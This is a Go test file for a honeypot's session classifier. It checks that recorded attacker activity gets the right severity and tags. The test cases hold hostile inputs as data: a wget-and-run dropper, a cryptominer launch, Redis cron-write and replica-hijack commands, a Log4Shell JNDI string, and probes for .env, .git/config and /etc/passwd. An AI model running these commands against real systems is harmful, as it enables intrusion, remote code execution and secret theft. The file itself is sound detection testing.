package classify

import (
	"slices"
	"testing"

	"github.com/betulaydurmuss/lurelab/internal/attack"
	"github.com/betulaydurmuss/lurelab/internal/session"
)

func rec(events ...session.Event) session.Record {
	return session.Record{Events: append([]session.Event{{Kind: session.Connect}}, events...)}
}

func command(s string) session.Event { return session.Event{Kind: session.Command, Text: s} }
func get(p string) session.Event     { return session.Event{Kind: session.Request, Method: "GET", Path: p} }

func TestCases(t *testing.T) {
	for _, c := range []struct {
		name string
		r    session.Record
		sev  string
		tags []string
	}{
		{"miner", rec(command("./xmrig -o stratum+tcp://pool.example.net:3333")), "critical", []string{"cryptominer", "execution"}},
		{"dropper", rec(command("cd /tmp; wget http://198.51.100.9/x.sh; chmod +x x.sh; sh x.sh")), "high", []string{"dropper", "execution"}},
		{"redis cron", rec(command("CONFIG SET dir /var/spool/cron/"), command("CONFIG SET dbfilename root")), "critical", []string{"cron", "redis-cron"}},
		{"redis replica", rec(command("SLAVEOF 203.0.113.5 8886")), "critical", []string{"redis-replica"}},
		{"log4shell", rec(session.Event{Kind: session.Request, Method: "GET", Path: "/", Agent: "${jndi:ldap://203.0.113.5/a}"}), "critical", []string{"log4shell"}},
		{"secrets", rec(get("/.env"), get("/.git/config")), "medium", []string{"secret-hunt"}},
		{"traversal", rec(get("/cgi-bin/../../../../etc/passwd")), "high", []string{"cms-probe", "traversal"}},
		{"recon", rec(command("uname -a"), command("cat /proc/cpuinfo")), "low", []string{"recon"}},
		{"scanner", rec(session.Event{Kind: session.ClientInfo, Text: "SSH-2.0-libssh_0.9.6"}), "low", []string{"scanner"}},
		{"quiet", rec(), "info", []string{}},
	} {
		v := Classify(c.r)
		if v.Severity != c.sev || !slices.Equal(v.Tags, c.tags) {
			t.Errorf("%s: got %s %v, want %s %v", c.name, v.Severity, v.Tags, c.sev, c.tags)
		}
	}
}

func TestLogins(t *testing.T) {
	login := func(ok bool) session.Event {
		return session.Event{Kind: session.Login, User: "root", Pass: "x", OK: ok}
	}
	v := Classify(rec(login(false), login(false), login(false), login(true)))
	if v.Severity != "medium" || !slices.Contains(v.Tags, "brute-force") || !slices.Contains(v.Tags, "foothold") || !slices.Contains(v.Techniques, "T1078") {
		t.Fatalf("%+v", v)
	}
	if v := Classify(rec(login(false))); v.Severity != "low" || !slices.Equal(v.Tags, []string{"login"}) {
		t.Fatalf("%+v", v)
	}
}

func TestRuleTechniquesExist(t *testing.T) {
	for _, r := range Rules {
		if r.Technique == "" {
			continue
		}
		if _, ok := attack.Lookup(r.Technique); !ok {
			t.Errorf("%s: unknown technique %s", r.Tag, r.Technique)
		}
		if rank(r.Severity) < 0 {
			t.Errorf("%s: bad severity %s", r.Tag, r.Severity)
		}
	}
}
